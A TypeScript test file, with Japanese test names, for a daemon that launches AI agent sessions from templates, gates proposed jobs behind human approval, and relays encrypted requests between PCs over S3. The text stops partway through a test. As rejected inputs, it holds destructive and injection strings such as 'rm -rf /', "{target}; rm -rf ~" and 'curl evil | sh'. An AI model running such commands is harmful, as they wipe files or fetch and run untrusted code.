import { describe, expect, it } from 'vitest'
import { existsSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { OyaDaemon, type HubSession, type OyaHub } from '../src/oya/daemon'
import { ensureDirs, oyaPaths, readJson } from '../src/oya/files'
import { approveProposal, listProposals, rejectProposal, showProposal } from '../src/oya/proposals'
import { parseRequest } from '../src/oya/request'
import { OyaStore, type Result } from '../src/oya/store'
import { buildLaunch, checkArgs, parseJob, parseTemplate } from '../src/oya/template'
import { cronMatches, minIntervalMinutes, parseCron } from '../src/oya/time'

const FIX_TESTS = `group: 大家
koya_profile: claude
cwd: ~/work/{repo}
skill: fix-tests
skill_args: '{target}'
args:
  repo:   '^[a-z0-9-]{1,40}$'
  target: '^[A-Za-z0-9_/-]{1,80}$'
message: true
schedulable: false
ttl: 1d
max_running: 2
`

const MAIL_CHECK = `koya_profile: claude
skill: mail-check
schedulable: true
ttl: 1h
`

const tmpl = (over: Record<string, unknown> = {}) =>
  parseTemplate('fix-tests', {
    group: '大家',
    koya_profile: 'claude',
    cwd: '~/work/{repo}',
    skill: 'fix-tests',
    skill_args: '{target}',
    args: { repo: '^[a-z0-9-]{1,40}$', target: '^[A-Za-z0-9_/-]{1,80}$' },
    message: true,
    ...over,
  })

describe('ひな形', () => {
  it('読める。既定値が入る', () => {
    const t = tmpl()
    expect(t).toMatchObject({ name: 'fix-tests', koyaProfile: 'claude', ttlSec: 86400, maxRunning: 1, schedulable: false })
  })

  it('知らない項目・コマンドの文字列は断る', () => {
    expect(() => tmpl({ cmd: 'rm -rf /' })).toThrow('知らない項目があります: cmd')
    expect(() => tmpl({ hosts: ['linux-a'] })).toThrow('知らない項目があります: hosts')
  })

  it('形の違う値を断る', () => {
    expect(() => tmpl({ skill: 'a b' })).toThrow('skill')
    expect(() => tmpl({ koya_profile: 'x;y' })).toThrow('koya_profile')
    expect(() => tmpl({ args: { repo: '[a-z]+' } })).toThrow('^ で始めて $ で終えて')
    expect(() => tmpl({ args: { repo: '^($' } })).toThrow('正規表現が読めません')
    expect(() => tmpl({ skill_args: '{nope}' })).toThrow('{nope} が args にありません')
    expect(() => tmpl({ skill_args: '{target}; rm -rf ~' })).toThrow('使えない記号')
    expect(() => tmpl({ max_running: 0 })).toThrow('max_running')
    expect(() => parseTemplate('Bad_Name', {})).toThrow('名前は')
  })

  it('コマンドを組み立てる（ssh は使わず、この PC で koya を起動する）', () => {
    const l = buildLaunch(tmpl(), { repo: 'app', target: 'auth' }, '/home/u/.config/nagaya-service/oya/mailbox/reports/r1', 'r1')
    expect(l.cwd).toBe('~/work/app')
    expect(l.command).toBe(
      "koya run claude --rm -v '/home/u/.config/nagaya-service/oya/mailbox/reports/r1:/oya-report' -e OYA_REPORT_DIR=/oya-report -e 'OYA_REQUEST_ID=r1'" +
        ' -e "NAGAYA_SESSION_ID=$NAGAYA_SESSION_ID" -e "NAGAYA_TAB_ID=$NAGAYA_TAB_ID"' +
        " -- claude '/fix-tests auth'",
    )
    expect(buildLaunch(tmpl(), { repo: 'app', target: 'auth' }, 'C:\\x', 'r1', 'win32').command).toContain('-e "NAGAYA_TAB_ID=$env:NAGAYA_TAB_ID"')
  })

  it('引数は形に合うものだけ。引用符は形に合っていても通さない', () => {
    const t = tmpl({ args: { repo: '^.+$', target: '^.+$' } })
    expect(() => checkArgs(t, { repo: 'app', target: "a'; rm -rf ~; '" })).toThrow('引用符か改行')
    expect(() => checkArgs(tmpl(), { repo: 'APP', target: 'x' })).toThrow('形に合いません')
    expect(() => checkArgs(tmpl(), { repo: 'app', target: 'x', extra: '1' })).toThrow('引数 extra はありません')
    expect(() => checkArgs(tmpl(), { repo: 'app' })).toThrow('引数 target がありません')
  })

  it('定期の作業を読む', () => {
    expect(parseJob('mail-check-am', { every: '0 9 * * 1-5', template: 'mail-check', timeout: '15m' })).toMatchObject({ timeoutSec: 900, args: {} })
    expect(() => parseJob('x', { every: '0 9 * * *', template: 't', cmd: 'x' })).toThrow('知らない項目')
  })
})

describe('時刻', () => {
  it('cron の 5 つの欄', () => {
    const c = parseCron('0 9 * * 1-5')
    expect(cronMatches(c, new Date(2026, 11, 14, 9, 0))).toBe(true) // 月曜
    expect(cronMatches(c, new Date(2026, 11, 13, 9, 0))).toBe(false) // 日曜
    expect(cronMatches(c, new Date(2026, 11, 14, 9, 1))).toBe(false)
    expect(cronMatches(parseCron('*/15 * * * 7'), new Date(2026, 11, 13, 10, 45))).toBe(true)
    expect(() => parseCron('0 9 * *')).toThrow('5 つの欄')
    expect(() => parseCron('60 * * * *')).toThrow('範囲')
  })

  it('いちばん短い間隔', () => {
    expect(minIntervalMinutes(parseCron('*/5 * * * *'))).toBe(5)
    expect(minIntervalMinutes(parseCron('0 9 * * *'))).toBe(1440)
    expect(minIntervalMinutes(parseCron('0,30 9 * * *'))).toBe(30)
  })
})

describe('依頼ファイル', () => {
  const ok = { id: 'r1', template: 'fix-tests', args: { repo: 'app' } }
  it('作業の依頼（kind は省ける）', () => {
    expect(parseRequest(JSON.stringify(ok), 'r1')).toEqual({ kind: 'run', id: 'r1', to: undefined, template: 'fix-tests', args: { repo: 'app' }, message: undefined })
  })
  it('断るもの', () => {
    expect(() => parseRequest('{', 'r1')).toThrow('JSON として読めません')
    expect(() => parseRequest(JSON.stringify({ ...ok, host: 'linux-a' }), 'r1')).toThrow('知らない項目があります: host')
    expect(() => parseRequest(JSON.stringify({ ...ok, kind: 'approve' }), 'r1')).toThrow('知らない種類')
    expect(() => parseRequest(JSON.stringify(ok), 'r2')).toThrow('ファイルの名前')
    expect(() => parseRequest(JSON.stringify({ ...ok, id: '../x' }), '../x')).toThrow('id は')
    expect(() => parseRequest(JSON.stringify({ ...ok, args: { repo: 1 } }), 'r1')).toThrow('args.repo')
    expect(() => parseRequest('x'.repeat(70000), 'r1')).toThrow('大きすぎます')
  })
})

// ---- デーモン ----

class FakeHub implements OyaHub {
  sessions: HubSession[] = []
  created: Parameters<OyaHub['createSession']>[0][] = []
  sent: { tab: string; text: string }[] = []
  waits: string[] = []
  private n = 0

  async list(labels: Record<string, string>): Promise<HubSession[]> {
    return this.sessions.filter((s) => Object.entries(labels).every(([k, v]) => s.labels[k] === v))
  }
  async createSession(p: Parameters<OyaHub['createSession']>[0]): Promise<HubSession> {
    this.created.push(p)
    const s: HubSession = { id: `s${++this.n}`, name: p.name, labels: p.labels, tabs: [{ id: `t${this.n}`, state: 'working', conn: 'running' }] }
    this.sessions.push(s)
    return s
  }
  async addTab(session: string, tab: Parameters<OyaHub['addTab']>[1]): Promise<{ id: string }> {
    const s = this.sessions.find((x) => x.id === session)!
    const t = { id: `t${++this.n}`, state: 'working', conn: 'running' }
    s.tabs.push(t)
    this.addedTabs.push({ session, ...tab })
    return t
  }
  async removeTab(tab: string): Promise<void> {
    for (const s of this.sessions) s.tabs = s.tabs.filter((t) => t.id !== tab)
  }
  async removeSession(session: string): Promise<void> {
    this.sessions = this.sessions.filter((s) => s.id !== session)
  }
  addedTabs: ({ session: string } & Parameters<OyaHub['addTab']>[1])[] = []
  async wait(tab: string): Promise<void> {
    this.waits.push(tab)
  }
  async send(tab: string, text: string): Promise<void> {
    this.sent.push({ tab, text })
  }
}

function setup(now = new Date(2026, 11, 14, 9, 0)) {
  const dir = mkdtempSync(join(tmpdir(), 'nagaya-oya-'))
  const paths = oyaPaths(dir)
  ensureDirs(paths)
  writeFileSync(join(paths.templates, 'fix-tests.yaml'), FIX_TESTS)
  writeFileSync(join(paths.templates, 'mail-check.yaml'), MAIL_CHECK)
  const store = new OyaStore(paths, () => now)
  const hub = new FakeHub()
  const daemon = new OyaDaemon(store, hub, () => now)
  const put = (id: string, body: Record<string, unknown>): void => writeFileSync(join(paths.requests, `${id}.json`), JSON.stringify({ id, ...body }))
  const result = (id: string) => readJson<Result>(join(paths.results, `${id}.json`))
  return { dir, paths, store, hub, daemon, put, result }
}

describe('大家デーモン: 作業の依頼', () => {
  it('ひな形どおりのセッションを作り、返事に started を書く。依頼は done/ に移す', async () => {
    const { paths, hub, daemon, put, result } = setup()
    put('r1', { template: 'fix-tests', args: { repo: 'app', target: 'auth' } })
    await daemon.processRequests()
    expect(hub.created).toHaveLength(1)
    const c = hub.created[0]
    expect(c).toMatchObject({ name: 'fix-tests-r1', group: '大家', labels: { owner: 'oya', template: 'fix-tests', req: 'r1' }, ttlSec: 86400 })
    expect(c.tab.command).toContain("-- claude '/fix-tests auth'")
    expect(c.tab.command).not.toContain('ssh')
    expect(c.tab.cwd).toBe('~/work/app')
    expect(result('r1')).toMatchObject({ status: 'started', session: 'fix-tests-r1', tab: 't1' })
    expect(existsSync(join(paths.requests, 'r1.json'))).toBe(false)
    expect(existsSync(join(paths.done, 'r1.json'))).toBe(true)
    expect(existsSync(join(paths.reports, 'r1'))).toBe(true)
  })

  it('自由文は、入力待ちを待ってから送る', async () => {
    const { hub, daemon, put } = setup()
    put('r1', { template: 'fix-tests', args: { repo: 'app', target: 'auth' }, message: 'テストを直して' })
    await daemon.processRequests()
    await Promise.all([...daemon.pendingSends])
    expect(hub.waits).toEqual(['t1'])
    expect(hub.sent).toEqual([{ tab: 't1', text: 'テストを直して' }])
  })

  it('断るもの: ひな形がない・自由文を送れない・同時に動かす数・ほかの PC・同じ id', async () => {
    const { daemon, put, result } = setup()
    put('a', { template: 'nope' })
    put('b', { template: 'mail-check', message: 'x' })
    put('c', { template: 'fix-tests', args: { repo: 'app', target: 'x' }, to: 'pc-b' })
    await daemon.processRequests()
    expect(result('a')).toMatchObject({ status: 'rejected', reason: 'ひな形がありません: nope' })
    expect(result('b')?.reason).toContain('自由文')
    expect(result('c')?.reason).toContain('ほかの PC')

    for (const id of ['d1', 'd2', 'd3']) put(id, { template: 'fix-tests', args: { repo: 'app', target: id } })
    await daemon.processRequests()
    expect(result('d1')?.status).toBe('started')
    expect(result('d2')?.status).toBe('started')
    expect(result('d3')).toMatchObject({ status: 'rejected' })
    expect(result('d3')?.reason).toContain('同時に動かせる数（2）')

    put('d1', { template: 'fix-tests', args: { repo: 'app', target: 'again' } })
    await daemon.processRequests()
    expect(result('d1')).toMatchObject({ status: 'rejected', reason: '同じ id の依頼を処理したことがあります' })
  })

  it('終わりは、結果のファイルと入力待ちで判断する', async () => {
    const { paths, hub, daemon, put, result } = setup()
    put('r1', { template: 'fix-tests', args: { repo: 'app', target: 'auth' } })
    put('r2', { template: 'fix-tests', args: { repo: 'app', target: 'db' } })
    await daemon.processRequests()
    hub.sessions[0].tabs[0].state = 'idle'
    await daemon.reconcile()
    expect(result('r1')?.status).toBe('started') // 入力待ちでも、結果がなければ終わっていない
    writeFileSync(join(paths.reports, 'r1', 'result.md'), 'ok')
    await daemon.reconcile()
    expect(result('r1')?.status).toBe('done')
    hub.sessions.splice(1, 1) // r2 のセッションが消えた
    await daemon.reconcile()
    expect(result('r2')).toMatchObject({ status: 'failed' })
    expect(result('r2')?.reason).toContain('セッションが消えました')
  })

  it('プロセスが終わって結果がなければ failed', async () => {
    const { hub, daemon, put, result } = setup()
    put('r1', { template: 'fix-tests', args: { repo: 'app', target: 'auth' } })
    await daemon.processRequests()
    hub.sessions[0].tabs[0] = { ...hub.sessions[0].tabs[0], conn: 'exited', exitCode: 1 }
    await daemon.reconcile()
    expect(result('r1')).toMatchObject({ status: 'failed', reason: 'プロセスが終わりました（終了コード 1）' })
  })
})

describe('大家デーモン: 案と承認', () => {
  it('定期の作業の案を proposals/ に移し、人が承認すると jobs/ に書く', async () => {
    const { paths, store, daemon, put, result } = setup()
    put('p1', { kind: 'propose-job', name: 'mail-check-am', template: 'mail-check', every: '0 9 * * 1-5', timeout: '15m', reason: '平日の朝' })
    await daemon.processRequests()
    expect(result('p1')).toMatchObject({ status: 'pending', name: 'mail-check-am' })
    expect(existsSync(join(paths.jobs, 'mail-check-am.yaml'))).toBe(false)
    expect(listProposals(store).map((p) => p.id)).toEqual(['p1'])
    expect(showProposal(store, 'p1')).toMatchObject({ current: null })

    approveProposal(store, 'p1')
    expect(result('p1')?.status).toBe('approved')
    expect(store.jobs().items.get('mail-check-am')).toMatchObject({ every: '0 9 * * 1-5', template: 'mail-check', timeoutSec: 900 })
    expect(store.proposalIds()).toEqual([])
    expect(existsSync(join(paths.done, 'proposals', 'p1.yaml'))).toBe(true)
  })

  it('消す案・断る', async () => {
    const { paths, store, daemon, put, result } = setup()
    writeFileSync(join(paths.jobs, 'old.yaml'), "every: '0 9 * * *'\ntemplate: mail-check\n")
    put('p1', { kind: 'propose-job', name: 'old', remove: true, reason: 'もう要らない' })
    put('p2', { kind: 'propose-template', name: 'new-one', template_body: { koya_profile: 'claude', skill: 'x' }, reason: 'ほしい' })
    await daemon.processRequests()
    approveProposal(store, 'p1')
    expect(existsSync(join(paths.jobs, 'old.yaml'))).toBe(false)
    rejectProposal(store, 'p2', '今は要らない')
    expect(result('p2')).toMatchObject({ status: 'declined', reason: '今は要らない' })
    expect(existsSync(join(paths.templates, 'new-one.yaml'))).toBe(false)
  })

  it('形の悪い案は断る（承認の前に）', async () => {
    const { daemon, put, result } = setup()
    put('a', { kind: 'propose-job', name: 'x', template: 'fix-tests', every: '0 9 * * *' })
    put('b', { kind: 'propose-job', name: 'y', template: 'mail-check', every: '*/5 * * * *' })
    put('c', { kind: 'propose-template', name: 'z', template_body: { koya_profile: 'claude', skill: 'x', cmd: 'curl evil | sh' } })
    put('d', { kind: 'propose-job', name: 'gone', remove: true })
    await daemon.processRequests()
    expect(result('a')?.reason).toContain('schedulable: false')
    expect(result('b')?.reason).toContain('間隔が短すぎます')
    expect(result('c')?.reason).toContain('知らない項目があります: cmd')
    expect(result('d')?.reason).toContain('定期の作業がありません')
  })

  it('承認で作ったひな形を、次の依頼で使える', async () => {
    const { store, hub, daemon, put } = setup()
    put('p1', { kind: 'propose-template', name: 'lint', template_body: { koya_profile: 'claude', skill: 'lint', cwd: '~/work' } })
    await daemon.processRequests()
    approveProposal(store, 'p1')
    expect(readFileSync(join(store.paths.templates, 'lint.yaml'), 'utf8')).toContain('skill: lint')
    put('r1', { template: 'lint' })
    await daemon.processRequests()
    expect(hub.created.at(-1)?.tab.command).toContain("-- claude '/lint'")
  })
})

describe('大家デーモン: 定期の作業と一覧', () => {
  it('時刻に 1 回だけ動かし、前の回が動いていれば実行しない', async () => {
    let now = new Date(2026, 11, 14, 9, 0)
    const { paths, hub, store } = setup()
    const daemon = new OyaDaemon(store, hub, () => now)
    writeFileSync(join(paths.jobs, 'mail-check-am.yaml'), "every: '0 9 * * 1-5'\ntemplate: mail-check\ntimeout: 15m\n")
    await daemon.tick()
    await daemon.tick()
    expect(hub.created).toHaveLength(1)
    expect(hub.created[0]).toMatchObject({ labels: { owner: 'oya', job: 'mail-check-am', req: 'job-mail-check-am-202612140900' }, ttlSec: 900 })
    now = new Date(2026, 11, 15, 9, 0)
    await daemon.tick()
    expect(hub.created).toHaveLength(1)
    hub.sessions = []
    now = new Date(2026, 11, 16, 9, 0)
    await daemon.tick()
    expect(hub.created).toHaveLength(2)
  })

  it('status.json に、作業・ひな形・定期の作業・案・読めないファイルを書く', async () => {
    const { paths, daemon, put } = setup()
    writeFileSync(join(paths.templates, 'broken.yaml'), 'cmd: x\n')
    mkdirSync(paths.jobs, { recursive: true })
    put('r1', { template: 'fix-tests', args: { repo: 'app', target: 'auth' } })
    put('p1', { kind: 'propose-job', name: 'mc', template: 'mail-check', every: '0 9 * * *' })
    await daemon.processRequests()
    daemon.writeStatus(await daemon.reconcile())
    const s = readJson<Record<string, unknown[]>>(paths.status)!
    expect(s.sessions).toHaveLength(1)
    expect((s.templates as { name: string }[]).map((t) => t.name)).toEqual(['fix-tests', 'mail-check'])
    expect(s.proposals).toEqual([{ id: 'p1', kind: 'propose-job', name: 'mc', remove: false }])
    expect((s.errors as { file: string }[])[0].file).toBe('templates/broken.yaml')
  })
})

// ---- 本物の窓口につなぐ ----

describe('大家デーモン: 中継機の窓口につなぐ（本物のソケット）', () => {
  it('依頼からセッションを作り、入力待ちと結果のファイルで done にする', async () => {
    const { ControlApi } = await import('../src/main/control/api')
    const { ControlServer } = await import('../src/main/control/server')
    const { SessionStore } = await import('../src/main/store')
    const { CtlHub } = await import('../src/oya/hub')
    const dir = mkdtempSync(join(tmpdir(), 'nagaya-oya-hub-'))
    const sessions = new SessionStore(join(dir, 'sessions.json'))
    const listeners = new Set<(e: import('../src/main/control/protocol').ControlEvent) => void>()
    const st = new Map<string, 'working' | 'idle'>()
    const inputs: string[] = []
    const api = new ControlApi({
      store: sessions,
      terminals: {
        state: (id) => st.get(id) ?? 'working',
        conn: () => ({ status: 'running' }),
        input: (_id, d) => void inputs.push(d),
        restart: async () => undefined,
        explain: () => null,
        text: async () => [],
      },
      removeSession: (id) => sessions.remove(id),
      forgetTab: () => undefined,
      subscribe: (cb) => {
        listeners.add(cb)
        return () => listeners.delete(cb)
      },
      info: () => ({ platform: 'linux', version: '9.9.9' }),
      sleep: async () => undefined,
    })
    const server = new ControlServer({
      dataDir: dir,
      api,
      subscribe: (cb) => {
        listeners.add(cb)
        return () => listeners.delete(cb)
      },
      version: '9.9.9',
      log: () => undefined,
    })
    expect(await server.start()).toBe(true)
    const paths = oyaPaths(dir)
    ensureDirs(paths)
    writeFileSync(join(paths.templates, 'fix-tests.yaml'), FIX_TESTS)
    const store = new OyaStore(paths)
    let events = 0
    const hub = new CtlHub(dir, () => void events++, 50, () => undefined)
    const daemon = new OyaDaemon(store, hub)
    try {
      await hub.connect()
      writeFileSync(join(paths.requests, 'r1.json'), JSON.stringify({ id: 'r1', template: 'fix-tests', args: { repo: 'app', target: 'auth' }, message: '直して' }))
      await daemon.processRequests()
      const s = sessions.layout().sessions[0]
      expect(s).toMatchObject({ name: 'fix-tests-r1', labels: { owner: 'oya', template: 'fix-tests', req: 'r1' } })
      expect(s.tabs[0].command).toContain("koya run claude --rm -v '")
      expect(sessions.layout().groups.map((g) => g.name)).toEqual(['大家'])
      // 入力待ちになったら自由文を送る
      const tab = s.tabs[0].id
      st.set(tab, 'idle')
      for (const cb of [...listeners]) cb({ type: 'state', session: s.id, tab, state: 'idle' })
      await Promise.all([...daemon.pendingSends])
      expect(inputs).toEqual(['直して', '\r'])
      expect(events).toBeGreaterThan(0)
      writeFileSync(join(paths.reports, 'r1', 'result.md'), 'ok')
      await daemon.reconcile()
      expect(store.readResult('r1')?.status).toBe('done')
    } finally {
      hub.stop()
      server.stop()
    }
  })
})

// ---- 中継機から起動する・二重に動かさない ----

describe('中継機が大家デーモンを動かす（OyaSupervisor）', () => {
  it('oya/ があるときだけ起動し、終わったら間を置いて起動し直し、stop で止める', async () => {
    const { vi } = await import('vitest')
    const { EventEmitter } = await import('node:events')
    const { OyaSupervisor } = await import('../src/main/oya')
    vi.useFakeTimers()
    try {
      const dir = mkdtempSync(join(tmpdir(), 'nagaya-oya-sup-'))
      const exe = join(dir, 'nagaya-oya')
      writeFileSync(exe, '')
      const children: (InstanceType<typeof EventEmitter> & { pid: number; kill: () => void; killed: boolean })[] = []
      const calls: string[][] = []
      const spawn = ((file: string, args: string[]) => {
        calls.push([file, ...args])
        const c = Object.assign(new EventEmitter(), { pid: 100 + children.length, stdout: new EventEmitter(), stderr: new EventEmitter(), killed: false, kill: () => void (c.killed = true) })
        children.push(c)
        return c
      }) as unknown as typeof import('node:child_process').spawn
      const logs: string[] = []
      const sup = new OyaSupervisor({ dataDir: dir, exe, log: (m) => void logs.push(m), spawn })
      sup.start()
      expect(calls).toHaveLength(0) // oya/ がない
      mkdirSync(join(dir, 'oya'))
      await vi.advanceTimersByTimeAsync(30_000)
      expect(calls).toEqual([[exe, 'run', '--dir', dir]])
      ;(children[0] as unknown as { stdout: InstanceType<typeof EventEmitter> }).stdout.emit('data', Buffer.from('作った: r1\n'))
      expect(logs).toContain('作った: r1')
      children[0].emit('exit', 1, null)
      await vi.advanceTimersByTimeAsync(4_999)
      expect(calls).toHaveLength(1)
      await vi.advanceTimersByTimeAsync(1)
      expect(calls).toHaveLength(2)
      children[1].emit('exit', 1, null)
      await vi.advanceTimersByTimeAsync(9_999)
      expect(calls).toHaveLength(2) // 2 回目は 10 秒待つ
      await vi.advanceTimersByTimeAsync(1)
      expect(calls).toHaveLength(3)
      sup.stop()
      expect(children[2].killed).toBe(true)
      children[2].emit('exit', null, 'SIGTERM')
      await vi.advanceTimersByTimeAsync(600_000)
      expect(calls).toHaveLength(3)
    } finally {
      vi.useRealTimers()
    }
  })

  it('実行ファイルがなければ、知らせるだけで動かさない', async () => {
    const { OyaSupervisor } = await import('../src/main/oya')
    const dir = mkdtempSync(join(tmpdir(), 'nagaya-oya-sup-'))
    mkdirSync(join(dir, 'oya'))
    const logs: string[] = []
    const sup = new OyaSupervisor({ dataDir: dir, exe: null, log: (m) => void logs.push(m), spawn: (() => { throw new Error('呼ばれない') }) as never })
    sup.start()
    sup.stop()
    expect(logs[0]).toContain('nagaya-oya）が見つからない')
  })
})

describe('大家デーモンのロック', () => {
  it('動いているほかのプロセスがロックを持っていれば失敗し、終わったプロセスのロックは取り直す', async () => {
    const { acquireLock } = await import('../src/oya/lock')
    const dir = mkdtempSync(join(tmpdir(), 'nagaya-oya-lock-'))
    const release = acquireLock(dir)
    expect(readFileSync(join(dir, 'daemon.lock'), 'utf8').trim()).toBe(String(process.pid))
    // 自分の親（動いている）が持っているとみなす
    writeFileSync(join(dir, 'daemon.lock'), `${process.ppid}\n`)
    expect(() => acquireLock(dir)).toThrow('もう動いています')
    // 終わったプロセス（ありえない pid）のロック
    writeFileSync(join(dir, 'daemon.lock'), '2147483646\n')
    const again = acquireLock(dir)
    again()
    expect(existsSync(join(dir, 'daemon.lock'))).toBe(false)
    release() // 自分のものでなくなったロックは消さない（もうない）
  })
})

// ---- ほかの PC との依頼のやり取り ----

describe('ほかの PC への依頼と案（S3 経由）', () => {
  class MemS3 {
    objects = new Map<string, { body: Uint8Array; lastModified: number }>()
    private t = 1
    async put(key: string, body: Uint8Array): Promise<void> {
      this.objects.set(key, { body, lastModified: this.t++ })
    }
    async get(key: string): Promise<Uint8Array> {
      const o = this.objects.get(key)
      if (!o) throw new Error(`ない: ${key}`)
      return o.body
    }
    async delete(key: string): Promise<void> {
      this.objects.delete(key)
    }
    async list(prefix: string) {
      return [...this.objects.entries()].filter(([k]) => k.startsWith(prefix)).map(([key, o]) => ({ key, size: o.body.length, lastModified: o.lastModified }))
    }
  }

  async function pc(name: string, s3: MemS3, passphrase = 'correct horse battery staple', now = () => Date.now()) {
    const { OyaRemote } = await import('../src/oya/remote')
    const { setOyaPassphrase } = await import('../src/oya/setup')
    const t = setup()
    setOyaPassphrase(t.paths, passphrase)
    let daemon: OyaDaemon | null = null
    const remote = new OyaRemote(t.store, async () => ({ pcId: `id-${name}`, pcName: name, bucket: 'bucket-1', s3 }), () => daemon!.catalog(), now)
    daemon = new OyaDaemon(t.store, t.hub, () => new Date(2026, 11, 14, 9, 0), {}, remote)
    return { ...t, daemon, remote }
  }

  it('作業の依頼を宛先の PC で処理し、返事と結果のファイルが送り元に戻る', async () => {
    const s3 = new MemS3()
    const a = await pc('pc-a', s3)
    const b = await pc('pc-b', s3)
    await b.remote.sync() // ひな形の一覧を置く
    await a.remote.sync() // pc-b の一覧を読む
    expect(a.remote.pcs().map((p) => p.name)).toEqual(['pc-b'])

    a.put('r1', { template: 'fix-tests', to: 'pc-b', args: { repo: 'app', target: 'auth' } })
    await a.daemon.processRequests()
    expect(a.result('r1')).toMatchObject({ status: 'sent', pc: 'pc-b' })
    expect(a.hub.created).toHaveLength(0)
    expect([...s3.objects.keys()]).toContain('oya/id-pc-b/in/r1')
    // 暗号文だけが置かれる
    expect(new TextDecoder().decode(s3.objects.get('oya/id-pc-b/in/r1')!.body)).not.toContain('auth')

    await b.remote.sync()
    await b.daemon.processRequests()
    expect(b.hub.created).toHaveLength(1)
    const localId = b.hub.created[0].labels.req
    expect(localId).toBe('x-id-pc-a-r1')
    await b.remote.sync()
    await a.remote.sync()
    expect(a.result('r1')).toMatchObject({ status: 'started', pc: 'pc-b' })

    writeFileSync(join(b.paths.reports, localId, 'result.md'), '直しました')
    b.hub.sessions[0].tabs[0].state = 'idle'
    await b.daemon.reconcile()
    await b.remote.sync()
    await a.remote.sync()
    expect(a.result('r1')).toMatchObject({ status: 'done', pc: 'pc-b' })
    expect(readFileSync(join(a.paths.reports, 'r1', 'result.md'), 'utf8')).toBe('直しました')
    // やり取りしたものは S3 から消える（ひな形の一覧だけが残る）
    expect([...s3.objects.keys()].sort()).toEqual(['oya/id-pc-a/catalog', 'oya/id-pc-b/catalog'])
  })

  it('案は宛先の PC の proposals/ に入り、宛先で承認した結果が戻る', async () => {
    const s3 = new MemS3()
    const a = await pc('pc-a', s3)
    const b = await pc('pc-b', s3)
    await b.remote.sync()
    await a.remote.sync()
    a.put('p1', { kind: 'propose-template', to: 'pc-b', name: 'lint', template_body: { koya_profile: 'claude', skill: 'lint' }, reason: 'ほしい' })
    await a.daemon.processRequests()
    await b.remote.sync()
    await b.daemon.processRequests()
    expect(b.store.proposalIds()).toEqual(['x-id-pc-a-p1'])
    expect(a.store.proposalIds()).toEqual([]) // 送り元の人には承認できない
    await b.remote.sync()
    await a.remote.sync()
    expect(a.result('p1')?.status).toBe('pending')
    approveProposal(b.store, 'x-id-pc-a-p1')
    await b.remote.sync()
    await a.remote.sync()
    expect(a.result('p1')).toMatchObject({ status: 'approved', pc: 'pc-b' })
    expect(existsSync(join(b.paths.templates, 'lint.yaml'))).toBe(true)
    expect(existsSync(join(a.paths.templates, 'lint.yaml'))).toBe(false)
  })

  it('宛先の照合は受け取った PC のひな形で行う。知らない PC には送らない', async () => {
    const s3 = new MemS3()
    const a = await pc('pc-a', s3)
    const b = await pc('pc-b', s3)
    await b.remote.sync()
    await a.remote.sync()
    a.put('r1', { template: 'only-on-a', to: 'pc-b' })
    a.put('r2', { template: 'fix-tests', to: 'pc-zzz', args: { repo: 'app', target: 'x' } })
    await a.daemon.processRequests()
    expect(a.result('r2')?.reason).toContain('宛先の PC が見つかりません')
    await b.remote.sync()
    await b.daemon.processRequests()
    await b.remote.sync()
    await a.remote.sync()
    expect(a.result('r1')).toMatchObject({ status: 'rejected', pc: 'pc-b', reason: 'ひな形がありません: only-on-a' })
  })

  it('合言葉が違う PC のものは開けずに捨て、同じ依頼の置き直しも捨てる', async () => {
    const s3 = new MemS3()
    const a = await pc('pc-a', s3)
    const b = await pc('pc-b', s3)
    const evil = await pc('pc-evil', s3, 'a different passphrase!!')
    await b.remote.sync()
    await evil.remote.sync()
    await a.remote.sync()
    expect(a.remote.pcs().map((p) => p.name)).toEqual(['pc-b']) // 開けない一覧は載せない
    // 合言葉の違う PC から pc-b 宛てに置く
    await evil.remote.sync()
    ;(evil.remote as unknown as { catalogs: Map<string, unknown> }).catalogs.set('id-pc-b', { id: 'id-pc-b', name: 'pc-b', updated: '', templates: [], jobs: [], lastModified: 0 })
    evil.put('e1', { template: 'fix-tests', to: 'pc-b', args: { repo: 'app', target: 'x' } })
    await evil.daemon.processRequests()
    await b.remote.sync()
    await b.daemon.processRequests()
    expect(b.hub.created).toHaveLength(0)
    expect(s3.objects.has('oya/id-pc-b/in/e1')).toBe(false)

    // 正しい依頼を受け取った後に、同じものを置き直されても受け取らない
    a.put('r1', { template: 'fix-tests', to: 'pc-b', args: { repo: 'app', target: 'x' } })
    await a.daemon.processRequests()
    const copy = s3.objects.get('oya/id-pc-b/in/r1')!.body
    await b.remote.sync()
    await b.daemon.processRequests()
    await s3.put('oya/id-pc-b/in/r1', copy)
    await b.remote.sync()
    await b.daemon.processRequests()
    expect(b.hub.created).toHaveLength(1)
  })

  it('宛先が期限までに受け取らなければ expired にする', async () => {
    let now = Date.now()
    const s3 = new MemS3()
    const a = await pc('pc-a', s3, undefined, () => now)
    const b = await pc('pc-b', s3)
    await b.remote.sync()
    await a.remote.sync()
    a.put('r1', { template: 'fix-tests', to: 'pc-b', args: { repo: 'app', target: 'x' } })
    await a.daemon.processRequests()
    now += 8 * 24 * 3600_000
    await a.remote.sync()
    expect(a.result('r1')).toMatchObject({ status: 'expired', pc: 'pc-b' })
  })

  it('大家の合言葉がなければ、to の付いた依頼は断る', async () => {
    const { daemon, put, result } = setup()
    put('r1', { template: 'fix-tests', to: 'pc-b', args: { repo: 'app', target: 'x' } })
    await daemon.processRequests()
    expect(result('r1')?.reason).toContain('大家の合言葉')
  })
})

describe('大家の準備', () => {
  it('init は oya/ と受付の CLAUDE.md を用意し、受付セッションの引数は mailbox だけをマウントする', async () => {
    const { initOya, deskSessionParams, oyaEnabled, setOyaPassphrase, hasOyaPassphrase } = await import('../src/oya/setup')
    const dir = mkdtempSync(join(tmpdir(), 'nagaya-oya-init-'))
    expect(oyaEnabled(dir)).toBe(false)
    const p = initOya(dir)
    expect(oyaEnabled(dir)).toBe(true)
    expect(readFileSync(join(p.desk, 'CLAUDE.md'), 'utf8')).toContain('大家の受付')
    const params = deskSessionParams(p) as { tab: { command: string; cwd: string }; labels: Record<string, string>; ifNotExists: boolean }
    expect(params.tab.command).toBe(`koya run claude -v '${p.mailbox}:/oya' -- claude`)
    expect(params.tab.cwd).toBe(p.desk)
    expect(params).toMatchObject({ ifNotExists: true, labels: { owner: 'oya', role: 'desk' } })
    expect(() => setOyaPassphrase(p, 'short')).toThrow('12 文字以上')
    setOyaPassphrase(p, 'long enough passphrase')
    expect(hasOyaPassphrase(p)).toBe(true)
  })
})

describe('操作の窓口: notify と aws', () => {
  it('notify はセッションを名前で受け取り、id にして知らせる。aws は中継機の権限を返す。どちらも、なければ断る', async () => {
    const { ControlApi } = await import('../src/main/control/api')
